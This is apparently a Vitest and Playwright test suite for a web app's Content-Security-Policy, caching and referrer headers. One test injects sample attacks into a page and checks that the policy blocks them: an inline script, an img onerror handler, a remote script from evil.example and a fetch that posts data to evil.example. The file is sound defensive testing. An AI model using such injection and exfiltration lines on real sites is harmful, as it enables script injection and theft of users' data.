// @vitest-environment node
/**
 * The built app under its own headers (milestone 21, decision 1085): the pages a member opens ask
 * for nothing the policy refuses, and a script that got into a page does not run.
 */
import { createServer } from "node:http";
import type { AddressInfo } from "node:net";
import type { Page } from "playwright";
import { afterAll, beforeAll, describe, expect, it, vi } from "vitest";
import { ASSET_RULES, contentPolicy, headersFile, inlineScripts, keptForGood } from "../headers";
import { type BuiltApp, startBuiltApp } from "./built-app";

vi.setConfig({ testTimeout: 90_000 });

describe("the policy", () => {
  it("names the page's own script by its hash, and the environment's API", () => {
    const html = '<script>a()</script><script type="module" src="/x.js"></script>';
    expect(inlineScripts(html)).toEqual(["'sha256-qVpDBgj7bpq5hMAcGp3AOc79J3Y1Z4HvySTwKrWDoy4='"]);
    const policy = contentPolicy("https://api.example/", html);
    expect(policy).toContain("connect-src 'self' https://api.example;");
    expect(policy).toMatch(/script-src 'self' 'sha256-[^;' ]+';/);
    expect(policy).toContain("frame-ancestors 'none'");
  });

  // What a worker asks for is held to `connect-src`, and the worker asks for a page's pictures.
  it("lets the service worker alone ask other sites, under a policy that replaces the page's", () => {
    const html = "<script>a()</script>";
    expect(contentPolicy("https://api.example/", html, true)).toContain(
      "connect-src 'self' https: http: https://api.example;",
    );
    const [everything = "", worker = ""] = headersFile("https://api.example/", html).split("\n\n");
    expect(everything.split("\n")[0]).toBe("/*");
    expect(everything).toContain("connect-src 'self' https://api.example;");
    expect(worker.split("\n").slice(0, 2)).toEqual(["/sw.js", "  ! Content-Security-Policy"]);
    expect(worker.match(/Content-Security-Policy/g)).toHaveLength(2);
  });
});

describe("files a browser may keep for good (#952)", () => {
  it("names each by its own name, the largest first, and never the folder", () => {
    const many = Array.from({ length: 120 }, (_, n) => ({
      path: `/assets/part${n}-abcd${1000 + n}.js`,
      bytes: n,
    }));
    const named = keptForGood([
      { path: "/index.html", bytes: 9_999 },
      { path: "/assets/no-hash.js", bytes: 9_999 },
      ...many,
    ]);
    expect(named).toHaveLength(ASSET_RULES);
    expect(named[0]).toBe("/assets/part119-abcd1119.js");
    const file = headersFile("https://api.example/", "", named);
    const rules = file.split("\n").filter((line) => line.startsWith("/"));
    // Cloudflare reads no more than a hundred.
    expect(rules.length).toBeLessThanOrEqual(100);
    expect(rules.filter((rule) => rule.includes("*"))).toEqual(["/*"]);
  });
});

describe("the built app under its headers", () => {
  let app: BuiltApp;
  beforeAll(async () => {
    app = await startBuiltApp({ main: {} });
  }, 180_000);
  afterAll(async () => {
    await app?.close();
  });

  /** Opens a page, and gives what the policy refused on it. */
  async function open(path: string, ready: (page: Page) => Promise<unknown>) {
    app.signIn("u1");
    const context = await app.browser.newContext();
    const page = await context.newPage();
    await page.addInitScript(() => {
      const refused: string[] = [];
      Object.assign(window, { refused });
      document.addEventListener("securitypolicyviolation", (event) =>
        refused.push(`${event.effectiveDirective} ${event.blockedURI}`),
      );
    });
    const answer = await page.goto(`${app.origin}${path}`);
    await ready(page);
    await page.waitForLoadState("networkidle").catch(() => {});
    const refused = () => page.evaluate(() => (window as unknown as { refused: string[] }).refused);
    return { page, answer, refused, close: () => context.close() };
  }

  it("refuses nothing the app's own pages ask for", async () => {
    const pages: Record<string, (page: Page) => Promise<unknown>> = {
      "/": (page) => page.locator("main").waitFor(),
      // An article with code and mathematics, a page with a diagram, and players.
      "/items/a1": (page) => page.locator(".reader-code").waitFor(),
      "/items/mm2": (page) => page.locator(".reader-diagram img").waitFor(),
      "/items/mm1": (page) => page.locator("main figure").first().waitFor(),
      "/encyclopedia": (page) => page.locator("main").waitFor(),
      "/periodicals": (page) => page.locator("main").waitFor(),
      "/membership": (page) => page.locator("main").waitFor(),
    };
    for (const [path, ready] of Object.entries(pages)) {
      const { refused, answer, close } = await open(path, ready);
      expect(answer?.headers()["content-security-policy"], path).toContain("script-src 'self'");
      expect(await refused(), path).toEqual([]);
      await close();
    }
  });

  it("lets a browser keep the app's files for good, and asks about the page, the worker and a name that is gone", async () => {
    const html = await (await fetch(`${app.origin}/`)).text();
    const entry = html.match(/src="(\/assets\/[^"]+\.js)"/)?.[1] ?? "";
    const control = async (path: string) =>
      (await fetch(`${app.origin}${path}`)).headers.get("cache-control");
    expect(await control(entry)).toContain("immutable");
    for (const path of ["/", "/sw.js", "/manifest.webmanifest", "/assets/gone-abcdefgh.js"])
      expect(await control(path), path).not.toContain("immutable");
  });

  it("runs no script that got into a page, and sends nothing to another site", async () => {
    const { page, refused, close } = await open("/", (page) => page.locator("main").waitFor());
    const ran = await page.evaluate(async () => {
      const script = document.createElement("script");
      script.textContent = "window.ran = 'inline'";
      document.body.append(script);
      const image = document.createElement("div");
      image.innerHTML = `<img src="data:," onerror="window.ran = 'handler'">`;
      document.body.append(image);
      const remote = document.createElement("script");
      remote.src = "https://evil.example/a.js";
      document.body.append(remote);
      const sent = await fetch("https://evil.example/", { method: "POST", body: "words" }).then(
        () => true,
        () => false,
      );
      await new Promise((resolve) => setTimeout(resolve, 300));
      return { ran: (window as unknown as { ran?: string }).ran ?? null, sent };
    });
    expect(ran).toEqual({ ran: null, sent: false });
    expect((await refused()).join("\n")).toMatch(
      /script-src-elem[\s\S]*connect-src https:\/\/evil/,
    );
    await close();
  });

  // X's video host answers 403 to a recording asked for from a page it does not know, and a
  // recording, unlike a frame, has no attribute to hold the page's name back (decision 1180).
  // The picture is asked for by the service worker, which its own policy lets (decision 1181).
  it("asks another site for a recording and a picture, and names itself to none", async () => {
    const asked: Record<string, string | null> = {};
    const host = createServer((request, response) => {
      asked[request.url ?? ""] = request.headers.referer ?? null;
      response.writeHead(404).end();
    });
    await new Promise<void>((resolve) => host.listen(0, "127.0.0.1", resolve));
    const there = `http://127.0.0.1:${(host.address() as AddressInfo).port}`;
    const { page, answer, close } = await open("/", (page) => page.locator("main").waitFor());
    expect(answer?.headers()["referrer-policy"]).toBe("no-referrer");
    // Under the worker, which is where a picture of another site was refused.
    await page.waitForFunction(() => navigator.serviceWorker.controller !== null);
    await page.evaluate(async (there) => {
      const settled = (element: HTMLElement) =>
        new Promise((resolve) => {
          element.addEventListener("error", resolve);
          element.addEventListener("load", resolve);
        });
      const video = document.createElement("video");
      const audio = document.createElement("audio");
      const picture = document.createElement("img");
      const all = [settled(video), settled(audio), settled(picture)];
      video.src = `${there}/video.mp4`;
      audio.src = `${there}/audio.mp3`;
      picture.src = `${there}/picture.png`;
      document.body.append(video, audio, picture);
      await Promise.all(all);
    }, there);
    await close();
    await new Promise((resolve) => host.close(resolve));
    expect(asked).toEqual({ "/video.mp4": null, "/audio.mp3": null, "/picture.png": null });
  });
});
